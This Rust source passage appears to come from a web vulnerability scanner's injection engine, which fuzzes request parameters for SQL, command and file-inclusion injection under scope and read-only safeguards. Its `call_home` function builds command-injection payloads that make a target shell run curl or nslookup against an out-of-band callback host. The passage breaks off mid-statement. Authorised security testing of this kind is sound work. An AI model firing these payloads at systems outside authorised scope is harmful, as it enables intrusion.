//! Active-injection oracle: fuzz discovered request parameters for SQL injection,
//! reflected XSS, OS command injection, and local file inclusion / path traversal.
//!
//! Every candidate flows through GENERATE -> DETECT -> CONFIRM -> REPORT, the same
//! correctness discipline as the template and authz engines: a hit is re-issued
//! (and, for differential/timing classes, checked against a control) before it is
//! reported. All probes are read-only and non-destructive -- SQLi/cmdi confirmation
//! is by DB-error signature, boolean/response differential, a benign `SLEEP`, or an
//! out-of-band OAST callback; never a state-changing payload.
//!
//! An injection *site* is one fuzzable location: a URL query parameter, a form-body
//! field (application/x-www-form-urlencoded), or a JSON-body field. The request the
//! target actually expects (method + body shape) is learned by the caller (form
//! parsing / OpenAPI ingestion / JS analysis) and passed in per endpoint.

use crate::engine::{AuthSpec, OastSpec};
use crate::listen::Listening;
use crate::oast::Callback;
use crate::probe::{
    self, Resp, is_server_error, json_typed, pct_decode, pct_encode, send, send_with, typed_default,
};
use cfx_finding::Finding;
use cfx_surface::action;
use serde::Deserialize;
use serde_json::{Value, json};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::Duration;
use tokio::sync::mpsc;
use transport::Client;

#[derive(Debug, Deserialize)]
pub struct InjectParams {
    #[serde(default)]
    pub endpoints: Vec<InjEndpoint>,
    #[serde(default = "d_timeout")]
    pub timeout_ms: u64,
    #[serde(default)]
    pub target: String,
    #[serde(default = "d_true")]
    pub evasive: bool,
    #[serde(default)]
    pub identify: Option<String>,
    #[serde(default)]
    pub auth: Option<AuthSpec>,
    /// Independent sessions for the same identity, one per worker.
    ///
    /// A single session is a bottleneck on any target that locks it per
    /// request - PHP does by default - because the target then serialises the
    /// whole pass however many workers we run. Worse, a time-based payload
    /// holds that lock for five or ten seconds while everything else queues
    /// behind it and times out, and a timeout is reported as "the endpoint did
    /// not answer", so the visible symptom is missing coverage.
    ///
    /// Empty (the default) means "use `auth` for everything", which is right
    /// for a stateless credential: a bearer token has no lock to contend on.
    #[serde(default)]
    pub auth_pool: Vec<AuthSpec>,
    #[serde(default)]
    pub oast: Option<OastSpec>,
    /// Opt-in to injecting into methods that overwrite or destroy a resource
    /// (DELETE, PUT, PATCH). Off by default, which is the same rail the
    /// authorization engine states: read-only is the safe default.
    ///
    /// This engine already refuses a URL that names an action, and the
    /// comment beside that refusal says testing a button "can also log the scan
    /// out, harden the target, or delete a customer's data; the second outcome is
    /// not worth the first". That reasoning applies word for word to a `DELETE`
    /// endpoint and was not being applied to it. Measured against Memos: a
    /// single DELETE endpoint in the list, 118 requests, and the record was gone.
    /// The pass noticed afterwards and said the endpoint "does not answer the way
    /// it did before", which is worth having and is not the same as not doing it.
    ///
    /// POST is deliberately NOT gated. It is the main injection surface (forms,
    /// search, login) and what it usually creates is recoverable, where an
    /// overwrite and a delete are not. Narrowing it to nothing would trade most
    /// of this engine's value for safety it does not need. What a POST is not sent
    /// is a payload that can make a DELETE or UPDATE behind it reach more rows than
    /// the request names: see `reaches_more_rows` and `Site::holds_a_list`. The NoSQL check
    /// is left out of it whole, since the operator it sends matches every record.
    #[serde(default)]
    pub test_writes: bool,
    /// Which classes to run (sqli/xss/cmdi/lfi); empty/null = all.
    #[serde(default, deserialize_with = "crate::probe::de_null_seq")]
    pub classes: Vec<String>,
    /// Endpoints probed concurrently. Same meaning as ambulo's and doorward's
    /// `tasks`, and clamped, because the target is someone's service.
    #[serde(default = "d_tasks")]
    pub tasks: usize,
    /// Addresses other engines observed on this workspace's estate, for a
    /// confirmed SSRF to be tested against. Addresses, deliberately, not
    /// findings: see `chain`.
    #[serde(default)]
    pub internal_targets: Vec<crate::chain::InternalTarget>,
    /// Destinations beyond the scan target that the OPERATOR has asserted they
    /// may test. Empty is the historical behaviour exactly. See `scope`.
    #[serde(default, deserialize_with = "crate::probe::de_null_seq")]
    pub scope: Vec<String>,
    /// Refuse private and reserved destinations at connect time. Absent = false,
    /// which is what an authorised customer scan gets: reaching your own
    /// internal network from your own node is the product. The free public
    /// tools set it, because there the caller is anonymous and the egress is
    /// ours.
    #[serde(default)]
    pub block_internal: bool,
    /// Follow redirects, up to three. Absent = true, which is how every pass has run.
    /// A caller that checks each destination itself sets it false, because a hop this
    /// engine follows is one that caller never sees.
    #[serde(default = "d_true")]
    pub follow_redirects: bool,
    /// Names pinned to addresses, `[["app.example.com", "203.0.113.7:443"], ...]`,
    /// used on every connection the pass makes, the opt-in smuggling probe's raw
    /// sockets included. A caller that has already decided which addresses of a name
    /// may be dialled sends them, so the name is not looked up again here and answered
    /// with somewhere else.
    #[serde(default)]
    pub resolve: Vec<(String, std::net::SocketAddr)>,
    /// Check certificates on every connection the pass's HTTP clients make to the
    /// target. The out-of-band API's client always checks them. Absent = false, which is how every pass has run: a
    /// scan has to reach hosts whose certificates are expired, self-signed or for
    /// another name. A caller that hands in a session captured where certificates were
    /// checked sets it, so the session is not sent to whoever answers the handshake for
    /// that host. The opt-in smuggling probe's raw sends carry no session and are not
    /// covered.
    #[serde(default)]
    pub verify_certs: bool,
    /// Where this op's connections go. Never read from the op's own fields: the
    /// daemon sets it from the egress wrapper the request came in, and a request
    /// without one gets `Inherit`.
    #[serde(skip)]
    pub egress: transport::Egress,
}
fn d_timeout() -> u64 {
    12_000
}
fn d_tasks() -> usize {
    DEFAULT_TASKS
}
fn d_true() -> bool {
    true
}
fn d_get() -> String {
    "GET".to_string()
}
fn d_form() -> String {
    "form".to_string()
}

#[derive(Debug, Deserialize, Clone)]
pub struct BodyField {
    pub name: String,
    #[serde(default)]
    pub value: String,
    /// Declared JSON type (from a spec): "string" | "integer" | "number" | "boolean" | "array" |
    /// "object". Lets the JSON body keep this field's baseline value well-typed so the request
    /// stays valid and the injection actually reaches the code, instead of the server rejecting a
    /// stringified number up front. `None` => treat as string.
    #[serde(default, rename = "type")]
    pub ty: Option<String>,
}

#[derive(Debug, Deserialize, Clone)]
pub struct InjEndpoint {
    #[serde(default = "d_get")]
    pub method: String,
    pub url: String,
    /// Query param names to fuzz, decoded or as they stand in `url`. Empty = every query param
    /// present in `url`.
    #[serde(default)]
    pub params: Vec<String>,
    /// Body fields to fuzz (their baseline values keep the request well-formed).
    #[serde(default)]
    pub body: Vec<BodyField>,
    /// "form" (x-www-form-urlencoded) or "json".
    #[serde(default = "d_form")]
    pub body_type: String,
    /// Path segments that are parameters rather than fixed route text.
    ///
    /// This is the strongest signal available and it comes from a contract: an
    /// OpenAPI `{id}`, or an operation in the asset graph whose request shape
    /// records the segment as a variable. Accepts either a 0-based segment
    /// index, or the segment's text (with or without `{}`), because callers
    /// have one or the other depending on where the endpoint came from.
    #[serde(default)]
    pub path_params: Vec<Value>,
}

impl InjEndpoint {
    /// The method of a request that carries the endpoint's body, if it has one. A GET with a
    /// body, which is also what one given with a body and no method is, goes out as a POST.
    fn method_with_body(&self) -> String {
        match self.method.to_uppercase().as_str() {
            "GET" if !self.body.is_empty() => "POST".to_string(),
            method => method.to_string(),
        }
    }
}

/// How what was held back is tested after all, for the end of the log line that says it was
/// not. It names the ways there are, since whoever reads the line may have started the scan
/// where writes cannot be enabled, and tells nobody to re-run it with an option it lacks. The
/// tool comes first: a request sent past `crossfyre mcp` is held to no scope file.
pub(crate) const WITH_WRITES: &str = "Testing it takes test_writes: set it on the same \
     crossfyre mcp tool, or send \"test_writes\": true with `plessor exec`, to a target you \
     may change.";

/// How many endpoints get a race burst in one scan. Small on purpose: see
/// `race`, where every probe is a state change that cannot be undone.
const MAX_RACE_ENDPOINTS: usize = 3;
const SLEEP_SECS: u64 = 5;
const SLEEP_THRESHOLD_MS: u128 = 3800;
// Two large coprime factors for the reflected-cmdi echo oracle. Their product is a distinctive
// 11-digit number that appears in the response only if a shell evaluated `$((A*B))`; the literal
// payload never contains it. Chosen so the product is unlikely to occur naturally in any page.
/// Out-of-band payloads carry their own deadline.
///
/// The probe injects a command that calls home. If the collector is
/// unreachable - no egress, a firewall, a lab with no route out - a bare
/// `curl` sits in a TCP connect for around two minutes, inside the target's
/// request handler, holding whatever worker served it. Ten of those per string
/// argument is how a scan stops the thing it is scanning: measured on dvga,
/// whose `systemDebug(arg:)` runs `ps {arg}` through os.popen, a GraphQL pass
/// left the application not answering at all, twice.
///
/// Three seconds is far longer than a callback needs and far shorter than a
/// worker can be spared. A target that cannot reach us in three seconds was
/// never going to confirm this finding anyway.
const OOB_CURL: &str = "curl -s --connect-timeout 2 --max-time 3";
/// BIND's nslookup accepts `-timeout=`; busybox ignores unknown options rather
/// than failing, so this is safe on both.
const OOB_NSLOOKUP: &str = "nslookup -timeout=2";

pub const CMDI_ECHO_A: u64 = 199_933;
pub const CMDI_ECHO_B: u64 = 314_573;
/// Endpoints tested in one pass. A cap belongs here, because a caller can hand
/// over an asset graph with thousands of endpoints and every one of them is
/// real traffic at somebody's service.
///
/// What did not belong here was taking it silently. `total` was the capped
/// number, so a pass handed 1040 endpoints reported "300/300 endpoints" and
/// looked complete, and the 740 it never touched were indistinguishable from
/// 740 clean ones. Measured against xssmaze that is the difference between 29%
/// recall and a pass that only ever saw 29% of the target.
const MAX_ENDPOINTS: usize = 300;
/// Endpoints probed at once. Injection is request-bound, not CPU-bound, and one
/// endpoint at a time meant a scan of a few dozen endpoints across every class
/// took long enough that callers capped it and lost coverage instead. Kept low
/// by default: a target being scanned is someone's production service.
const DEFAULT_TASKS: usize = 6;

/// Dedupe keys shared across the concurrent endpoint workers, for the checks
/// that are a property of a service or a path family rather than of one
/// endpoint (shadow versions, rate limiting, CORS, XML).
/// A finding that is built and waiting on an out-of-band callback.
///
/// Blind out-of-band detection used to block: every injection point registered
/// its own correlation, fired its payloads, then slept and polled four times
/// before giving up. Against a target with no shell - which is almost every
/// injection point on almost every target - that is several seconds of waiting
/// per point for a callback that will never come, and it dominated scan time.
/// A 45-endpoint application spent an hour idle, talking to the callback
/// service rather than to the target.
///
/// Nothing about out-of-band detection needs that wait. The callback only has
/// to arrive before the scan reports. So the payloads go out carrying a marker
/// that identifies the point that sent them, the finding is built and parked
/// here. The callbacks are read while the pass runs, and at its end the ones that came
/// say which of the parked findings are real.
pub struct PendingOob {
    /// The per-payload label inside the callback hostname.
    pub marker: String,
    /// Emitted verbatim if the callback this waits for comes.
    pub finding: Value,
    pub needs: Needs,
}

/// Which callback under a payload's marker proves its finding.
///
/// A mail scanner, a link preview or a security gateway looks up and fetches the hosts it
/// sees in text, so a callback alone does not say who made it.
pub enum Needs {
    /// Any.
    Callback,
    /// One to a host with a label only a shell could have written. See [`call_home`].
    Shell,
    /// A request. A name that was looked up and never requested is a finding of its own.
    Request { looked_up: Value },
}

impl PendingOob {
    /// The finding `callbacks` prove, if they prove one.
    pub fn proven<'a>(&'a self, callbacks: &HashSet<Callback>) -> Option<&'a Value> {
        if self.answered(callbacks) {
            return Some(&self.finding);
        }
        match &self.needs {
            Needs::Request { looked_up } if self.called(callbacks) => Some(looked_up),
            _ => None,
        }
    }

    pub fn called(&self, callbacks: &HashSet<Callback>) -> bool {
        callbacks.iter().any(|c| c.host.contains(&self.marker))
    }

    pub fn answered(&self, callbacks: &HashSet<Callback>) -> bool {
        callbacks
            .iter()
            .filter(|c| c.host.contains(&self.marker))
            .any(|c| match self.needs {
                Needs::Callback => true,
                Needs::Shell => c
                    .host
                    .split('.')
                    .any(|label| label == CMD_OS || label.parse() == Ok(CMDI_ECHO_A * CMDI_ECHO_B)),
                Needs::Request { .. } => c.requested,
            })
    }
}

/// Send each finding `callbacks` prove, one for each bug, and return how many were sent.
///
/// Two payloads of one bug can come to different proofs, the same path sent once to check an
/// address and once to fetch it. The stronger one is reported, whichever was sent first.
fn report_proven(
    mut pending: Vec<PendingOob>,
    callbacks: &HashSet<Callback>,
    found_seen: &SeenSet,
    tx: &mpsc::UnboundedSender<Value>,
) -> i64 {
    pending.sort_by_key(|p| !p.answered(callbacks));
    let mut found = 0;
    for p in &pending {
        if let Some(proven) = p.proven(callbacks)
            && seen_once(found_seen, finding_identity(proven))
        {
            let _ = tx.send(json!({"type":"finding","data": proven}));
            found += 1;
        }
    }
    found
}

/// What `%OS%` is in every Windows command prompt, as the callback server writes it.
const CMD_OS: &str = "windows_nt";

/// The payloads that make a shell call `host` home, started by `sep`.
///
/// Each host gets one more label in front, which a shell has to work out: the product of
/// two numbers, or on Windows a variable. A component that only finds the address in the
/// text has the label as it was sent, or drops it.
pub fn call_home(sep: &str, host: &str) -> Vec<String> {
    let close = match sep {
        "$(" => ")",
        "`" => "`",
        _ => "",
    };
    let product = format!("$(({CMDI_ECHO_A}*{CMDI_ECHO_B}))");
    let mut commands = vec![
        format!("{sep}{OOB_CURL} http://{product}.{host}/c{close}"),
        format!("{sep}{OOB_NSLOOKUP} {product}.{host}{close}"),
    ];
    // The two separators a Windows command prompt knows.
    if matches!(sep, "|" | "&&") {
        commands.push(format!("{sep}{OOB_NSLOOKUP} %OS%.{host}"));
    }
    commands
}

pub type OobQueue = std::sync::Mutex<Vec<PendingOob>>;

/// What makes two findings the same bug: class, path, parameter, injection
/// point. Not the URL - a routing parameter gives one sink many URLs.
///
/// Defined once because there are two emit paths. The per-site path reports as
/// it goes; the out-of-band path reports at the end of the pass when the
/// callbacks come back. Both have to answer "have we already said this?" the
/// same way, and when only the first one did, two injection points on one path
/// could each park a callback and both be reported.
pub fn finding_identity(f: &Value) -> String {
    format!(
        "{}|{}|{}|{}",
        f["vuln_class"].as_str().unwrap_or(""),
        path_only(f["url"].as_str().unwrap_or("")),
        f["param"].as_str().unwrap_or(""),
        f["location"].as_str().unwrap_or("")
    )
}

pub type SeenSet = std::sync::Mutex<HashSet<String>>;

/// True the first time this key is offered. The lock is taken and released
/// around the insert alone, never held across a request.
pub fn seen_once(seen: &SeenSet, key: String) -> bool {
    match seen.lock() {
        Ok(mut g) => g.insert(key),
        // A poisoned lock means another worker panicked; carry on rather than
        // taking the whole scan down with it.
        Err(p) => p.into_inner().insert(key),
    }
}
const MAX_SITES_PER_EP: usize = 16;

#[derive(Clone, Copy, PartialEq)]
enum Loc {
    Query,
    BodyForm,
    BodyJson,
    Path,
    Header,
}

/// One fuzzable location on one endpoint.
#[derive(Clone)]
struct Site {
    method: String,
    url: String, // full URL (query included)
    loc: Loc,
    param: String,      // the field/param being fuzzed (segment for Path)
    base_value: String, // its baseline value (keeps the request valid)
    // baseline body fields (for body sites): (name, value, declared JSON type)
    body: Vec<(String, String, Option<String>)>,
    /// Every query field this endpoint declares, with a baseline value, so a GET
    /// form is submitted the way a browser submits it: all of its fields, one of
    /// them carrying the payload. Empty when the endpoint declared none.
    query: Vec<(String, String)>,
    path_idx: usize, // which path segment (Loc::Path only)
}

impl Site {
    /// Render (url, optional (body, content-type)) with `param` set to `value`.
    fn render(&self, value: &str) -> (String, Option<(String, &'static str)>) {
        match self.loc {
            Loc::Query => {
                // Every declared field goes out, not only the fuzzed one. A GET
                // form is a form: Mutillidae's user-info page runs its query only
                // when `user-info-php-submit-button` is present, so sending
                // `username` alone reaches a page that renders the form and
                // executes nothing, and the endpoint reads as clean. The body
                // path has always done this; the query path did not, and the
                // asymmetry cost three answer-key entries.
                let mut url = self.url.clone();
                for (k, v) in &self.query {
                    if k != &self.param && current_value(&url, k).is_none() {
                        url = set_param(&url, k, v);
                    }
                }
                (set_param(&url, &self.param, value), None)
            }
            Loc::Path => (set_path_seg(&self.url, self.path_idx, value), None),
            // Header sites keep the URL + body untouched; the payload rides in a request header
            // instead (see `header_override`).
            Loc::Header => (self.url.clone(), None),
            Loc::BodyForm => {
                let body = self
                    .body
                    .iter()
                    .map(|(k, v, _)| {
                        let vv = if k == &self.param { value } else { v.as_str() };
                        format!("{}={}", pct_encode(k), pct_encode(vv))
                    })
                    .collect::<Vec<_>>()
                    .join("&");
                (
                    self.url.clone(),
                    Some((body, "application/x-www-form-urlencoded")),
                )
            }
            Loc::BodyJson => {
                let mut obj = serde_json::Map::new();
                for (k, v, ty) in &self.body {
                    // The FUZZED field carries the payload verbatim as a string (that is the
                    // injection). Every OTHER field is emitted with its declared JSON type so the
                    // body validates and the request reaches the code under test.
                    let jv = if k == &self.param {
                        Value::String(value.to_string())
                    } else {
                        json_typed(v, ty.as_deref())
                    };
                    obj.insert(k.clone(), jv);
                }
                (
                    self.url.clone(),
                    Some((Value::Object(obj).to_string(), "application/json")),
                )
            }
        }
    }
    /// Render a JSON body where the fuzzed field carries a RAW JSON value (e.g. an operator object
    /// `{"$gt":""}`) rather than a string. Used by the NoSQL probe. `None` unless this is a JSON body.
    fn render_body_json_raw(&self, raw: &Value) -> Option<(String, &'static str)> {
        if self.loc != Loc::BodyJson {
            return None;
        }
        let mut obj = serde_json::Map::new();
        for (k, v, ty) in &self.body {
            let jv = if k == &self.param {
                raw.clone()
            } else {
                json_typed(v, ty.as_deref())
            };
            obj.insert(k.clone(), jv);
        }
        Some((Value::Object(obj).to_string(), "application/json"))
    }

    /// The body with extra keys added at the TOP level, beside the real fields.
    ///
    /// Prototype pollution is not a per-parameter injection: `__proto__` has to
    /// be a sibling of the application's own fields, not the value of one of
    /// them. Rendering it through the per-parameter path produces
    /// `{"name": {"__proto__": ...}}`, which is just a nested object and
    /// pollutes nothing - a mistake that made the probe silently find nothing
    /// against a fixture built to be vulnerable.
    fn render_body_json_with(
        &self,
        extra: &serde_json::Map<String, Value>,
    ) -> Option<(String, &'static str)> {
        if self.loc != Loc::BodyJson {
            return None;
        }
        let mut obj = serde_json::Map::new();
        for (k, v, ty) in &self.body {
            obj.insert(k.clone(), json_typed(v, ty.as_deref()));
        }
        for (k, v) in extra {
            obj.insert(k.clone(), v.clone());
        }
        Some((Value::Object(obj).to_string(), "application/json"))
    }

    /// Does the parameter look like a list of ids, by its name (`ids`, `id[]`), its value
    /// (`5,6`) or its declared type?
    ///
    /// Such a value goes into an `IN (<value>)`, where `5 AND 1=1` is the number 1 and
    /// names row 1, and where MySQL takes the 0 of `'ab' AND '1'='2'` for every name that
    /// does not begin with a digit.
    fn holds_a_list(&self) -> bool {
        let name = self.param.to_ascii_lowercase();
        let indexed = name
            .strip_suffix(']')
            .and_then(|n| n.rsplit_once('['))
            .is_some_and(|(_, index)| index.bytes().all(|b| b.is_ascii_digit()));
        let is_id = |item: &str| {
            let item = item.trim();
            !item.is_empty()
                && item
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        };
        indexed
            || name.ends_with("ids")
            || (self.base_value.contains(',') && self.base_value.split(',').all(is_id))
            || self
                .body
                .iter()
                .any(|(k, _, ty)| *k == self.param && ty.as_deref() == Some("array"))
    }

    /// Request headers this site overrides for its payload. Empty for URL/body sites; for a Header
    /// site it carries the payload in the named request header.
    fn header_override(&self, value: &str) -> Vec<(String, String)> {
        match self.loc {
            Loc::Header => vec![(self.param.clone(), value.to_string())],
            _ => Vec::new(),
        }
    }
    /// The machine-readable half of `where_label`. Anything that groups, dedupes
    /// or filters findings keys on this, so it has to be one of a closed set of
    /// tokens. Six call sites were passing `where_label()` here instead, which
    /// put "query parameter `page`" in a field whose other values are "query" and
    /// "header": a finding that no dedup key could match and no filter could find.
    fn where_token(&self) -> &'static str {
        match self.loc {
            Loc::Query => "query",
            Loc::BodyForm | Loc::BodyJson => "body",
            Loc::Path => "path",
            Loc::Header => "header",
        }
    }

    fn where_label(&self) -> String {
        match self.loc {
            Loc::Query => format!("query parameter `{}`", self.param),
            Loc::BodyForm | Loc::BodyJson => format!("body parameter `{}`", self.param),
            Loc::Path => format!("URL path segment `{}`", self.param),
            Loc::Header => format!("request header `{}`", self.param),
        }
    }
}

pub async fn run(mut params: InjectParams, tx: mpsc::UnboundedSender<Value>) {
    let _ = tx.send(json!({"type":"ack","target": params.target}));
    if params.endpoints.is_empty() {
        let _ = tx.send(json!({"type":"error","message":"injection testing needs at least one endpoint (run a crawl first, or provide endpoints)"}));
        let _ = tx.send(json!({"type":"done","found":0}));
        return;
    }
    // The caller's redirect policy and name pins hold for every client this pass
    // builds, the open-redirect client and a race burst's included.
    let redirect = if params.follow_redirects {
        transport::Redirect::Limited(3)
    } else {
        transport::Redirect::None
    };
    // Injection probes send a benign SLEEP, so the timeout floor must clear it.
    let client = match probe::try_build_client(
        probe::ClientOpts {
            evasive: params.evasive,
            identify: params.identify.clone(),
            auth: params.auth.as_ref(),
            target: &params.target,
            timeout_ms: params.timeout_ms,
            block_internal: params.block_internal,
            egress: &params.egress,
            // Room for the DOUBLED sleep the time-based oracle uses to prove the
            // delay tracks the number we asked for. Sized for one sleep, the
            // confirming request times out and every real time-based finding is
            // lost with the false ones.
            min_timeout_ms: SLEEP_SECS * 2 * 1000 + 3000,
            verify_certs: params.verify_certs,
        },
        redirect,
        params.resolve.clone(),
    ) {
        Ok(c) => c,
        Err(e) => {
            let _ = tx.send(json!({"type":"error","message": e}));
            return;
        }
    };
    // One client per session in the pool. Workers take one each, so two workers
    // never contend on the same server-side session lock.
    let session_clients: Vec<Client> = params
        .auth_pool
        .iter()
        .skip(1)
        .filter_map(|a| {
            probe::build_client_with(
                probe::ClientOpts {
                    evasive: params.evasive,
                    identify: params.identify.clone(),
                    auth: Some(a),
                    target: &params.target,
                    timeout_ms: params.timeout_ms,
                    min_timeout_ms: SLEEP_SECS * 2 * 1000 + 3000,
                    block_internal: params.block_internal,
                    egress: &params.egress,
                    verify_certs: params.verify_certs,
                },
                redirect,
                params.resolve.clone(),
            )
        })
        .collect();
    if !session_clients.is_empty() {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "{} independent sessions in use, so workers do not queue behind one another on the \
                 target's session lock",
                session_clients.len() + 1
            )
        }));
    }

    // A redirect-following client hides the 3xx + Location the open-redirect oracle needs, so build a
    // second client with redirects disabled just for that probe.
    let client_nr = probe::build_client_with(
        probe::ClientOpts {
            evasive: params.evasive,
            identify: params.identify.clone(),
            auth: params.auth.as_ref(),
            target: &params.target,
            timeout_ms: params.timeout_ms,
            min_timeout_ms: 0,
            block_internal: params.block_internal,
            egress: &params.egress,
            verify_certs: params.verify_certs,
        },
        transport::Redirect::None,
        params.resolve.clone(),
    );
    let oast = match &params.oast {
        Some(s) if !s.domains.is_empty() && !s.api_url.is_empty() => {
            crate::oast::OastClient::from_spec(s.domains.clone(), &s.api_url)
        }
        _ => crate::oast::OastClient::from_env(),
    };
    // Registering, polling and deregistering go through a client of their own, so the
    // session handed in for the target does not go to the out-of-band API.
    let oast_http = oast.as_ref().and_then(|_| {
        probe::oast_client_or_say(
            probe::oast_client(
                params.evasive,
                params.identify.clone(),
                &params.target,
                params.timeout_ms,
                params.block_internal,
                &params.egress,
            ),
            &tx,
        )
    });

    let handed_in = params.endpoints.len();
    // Endpoints that have somewhere to inject go first, because the cap below
    // throws the rest away and until now it threw away whatever happened to be
    // at the end of the caller's list.
    //
    // Measured end to end: ambulo's crawl of xssmaze returns 2328 endpoints and
    // 1259 of them carry no parameter at all, so in discovery order a capped
    // pass spends about half its budget where there is nothing to inject into.
    // Handing the same list over, the cap tested 207 findings' worth of
    // endpoints before this and 250 after, on the same 300-endpoint budget.
    //
    // The hit rates are what make it worth sorting rather than the timings: 7
    // findings from 300 parameterless endpoints against 250 from 300 with a
    // parameter. Wall time on this target is not a usable comparison, because
    // it is dominated by the pacer rather than by the work (see the note on
    // pacing variance in limeyard's xssmaze truth).
    //
    // A stable partition rather than a sort, so a caller that ordered its list
    // deliberately keeps that order inside each group. Nothing is dropped that
    // would not have been dropped anyway, and under the cap the set tested is
    // identical.
    let mut endpoints = std::mem::take(&mut params.endpoints);
    let injectable = |e: &InjEndpoint| {
        !e.params.is_empty()
            || !e.body.is_empty()
            || !e.path_params.is_empty()
            || !query_param_names(&e.url).is_empty()
    };
    endpoints.sort_by_key(|e| !injectable(e));
    let with_surface = endpoints.iter().filter(|e| injectable(e)).count();
    params.endpoints = endpoints;

    let total = handed_in.min(MAX_ENDPOINTS) as i64;
    if handed_in > MAX_ENDPOINTS {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "endpoint list truncated: {handed_in} handed in, {MAX_ENDPOINTS} will be \
                 tested, {} dropped. {with_surface} of the {handed_in} carry a parameter, a \
                 body field or a path parameter, and those were moved to the front so the \
                 cap falls on the ones with nowhere to inject first. The dropped endpoints \
                 were not examined, so they are not evidence about the target. Split the \
                 list across passes to cover them.",
                handed_in - MAX_ENDPOINTS
            ),
            "endpoints_handed_in": handed_in,
            "endpoints_tested": MAX_ENDPOINTS,
            "endpoints_with_injection_surface": with_surface,
        }));
    }

    // Positions the corpus proves variable, computed once over every endpoint
    // we were given rather than per endpoint: the evidence for `/users/alice`
    // lives in `/users/bob`, which is a different endpoint.
    let varying = Arc::new(varying_path_indices(&params.endpoints));
    // Dedupe keys for the checks that belong to a service or a path family
    // rather than to one endpoint.
    let inv_seen: Arc<SeenSet> = Arc::new(SeenSet::default());
    let rl_seen: Arc<SeenSet> = Arc::new(SeenSet::default());
    let cors_seen: Arc<SeenSet> = Arc::new(SeenSet::default());
    // One bug, reported once. A routing parameter gives the same sink many
    // URLs - Mutillidae's hints-page-wrapper.php answers on a dozen values of
    // `level1HintIncludeFile`, all reaching one query - and reporting the same
    // SQL injection once per value is noise that buries the rest.
    let found_seen: Arc<SeenSet> = Arc::new(SeenSet::default());
    // ONE out-of-band correlation for the whole pass, and one queue of findings
    // waiting on it. Registering per injection point, then blocking on four
    // polls each, is what made a 45-endpoint scan take an hour while the target
    // sat idle at 0.09% CPU.
    // A registration that fails is a whole class untested, so SAY SO: the report looks the
    // same as a clean one.
    let oast = oast.map(Arc::new);
    let listening = match (&oast, &oast_http) {
        (Some(oc), Some(http)) => {
            let listening = Listening::start(oc, http).await;
            if listening.is_none() {
                let _ = tx.send(json!({
                    "type": "log",
                    "message": "out-of-band callbacks are UNAVAILABLE (registration failed after 3 \
                                attempts). Blind command injection, blind SSRF and blind XXE cannot be \
                                confirmed in this run; their absence from the results is not evidence."
                }));
            }
            listening
        }
        _ => None,
    };
    let oob_queue: Arc<OobQueue> = Arc::new(OobQueue::default());
    crate::probe::meter::reset();
    let xml_seen: Arc<SeenSet> = Arc::new(SeenSet::default());
    let classes = Arc::new(
        params
            .classes
            .iter()
            .map(|c| c.to_lowercase())
            .collect::<Vec<String>>(),
    );
    // Race conditions run only when named. Building the recipe here rather than
    // per endpoint keeps the identity fixed for the whole scan, which is what
    // makes the burst a race between one user's requests instead of eight
    // users' first requests.
    let race = classes.iter().any(|c| c == "race").then(|| {
        Arc::new(crate::race::Recipe {
            evasive: params.evasive,
            identify: params.identify.clone(),
            auth: params.auth.clone(),
            target: params.target.clone(),
            timeout_ms: params.timeout_ms,
            block_internal: params.block_internal,
            redirect,
            resolve: params.resolve.clone(),
            egress: params.egress.clone(),
            verify_certs: params.verify_certs,
        })
    });
    // The operator's authorisation list, parsed once. Anything unparseable is
    // refused and named rather than dropped, because a scan running with two of
    // five rules misunderstood produces results that mean something other than
    // what the operator thinks.
    let (authorised, refused) = crate::scope::parse(&params.scope);
    if !refused.is_empty() {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "{} scope entr{} refused and NOT authorised: {}. They are not treated as \
                 wildcards; anything they were meant to cover is out of scope for this pass.",
                refused.len(),
                if refused.len() == 1 { "y was" } else { "ies were" },
                refused.join(", ")
            )
        }));
    }
    if !authorised.is_empty() {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "{} destination(s) beyond the scan target are authorised for this pass by the \
                 workspace scope list.",
                authorised.len()
            )
        }));
    }
    let authorised_arc = Arc::new(authorised);
    // Scope is applied once, here, rather than inside the probe: a decision
    // about what may be touched belongs in one place, and filtering here means
    // the count of what was refused can be said out loud.
    let offered = params.internal_targets.len();
    let chain_targets: Vec<crate::chain::InternalTarget> = params
        .internal_targets
        .iter()
        .filter(|t| authorised_arc.admits(&t.host, Some(t.port)))
        .cloned()
        .collect();
    let refused_targets = offered - chain_targets.len();
    if refused_targets > 0 {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "{refused_targets} of {offered} address(es) other engines found are NOT in the \
                 authorised scope, so a confirmed SSRF will not be pointed at them. Add them to \
                 the workspace scope if you are authorised to test them."
            )
        }));
    }
    let chain_targets = Arc::new(chain_targets);
    // What the pass itself learns about the estate, and where it can be aimed.
    let learned: Arc<std::sync::Mutex<Vec<crate::chain::InternalTarget>>> =
        Arc::new(std::sync::Mutex::new(Vec::new()));
    let ssrf_sites: Arc<std::sync::Mutex<Vec<Site>>> = Arc::new(std::sync::Mutex::new(Vec::new()));
    if !chain_targets.is_empty() {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "{} address(es) other engines observed on this estate are available for a \
                 confirmed SSRF to be tested against. Each is checked against the authorised \
                 scope, and each is re-probed through the bug before it is reported: a pair of \
                 findings on one network is not a chain.",
                chain_targets.len()
            )
        }));
    }
    let skips = Arc::new(AtomicUsize::new(0));
    let answered = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let raw = Arc::new(crate::rawhttp::Route {
        egress: params.egress.clone(),
        block_internal: params.block_internal,
        resolve: params.resolve.clone(),
    });
    let race_budget = Arc::new(AtomicUsize::new(if race.is_some() {
        MAX_RACE_ENDPOINTS
    } else {
        0
    }));
    if race.is_some() {
        let _ = tx.send(json!({
            "type": "log",
            "message": format!(
                "race-condition checks are ON for up to {MAX_RACE_ENDPOINTS} endpoints. Each one sends {} identical requests at once and then two more, and every one of them is a real state change on the target: this check cannot ask its question without doing so.",
                crate::race::BURST
            )
        }));
    }
    let narrowed = |ep: &InjEndpoint| {
        reads_only(&ep.method) && !may_reach_more_rows(&ep.method_with_body(), params.test_writes)
    };
    // Said once a pass, since it is true of every POST in the list.
    if (classes.is_empty() || classes.iter().any(|c| c == "sqli" || c == "cmdi"))
        && params.endpoints.iter().any(narrowed)
    {
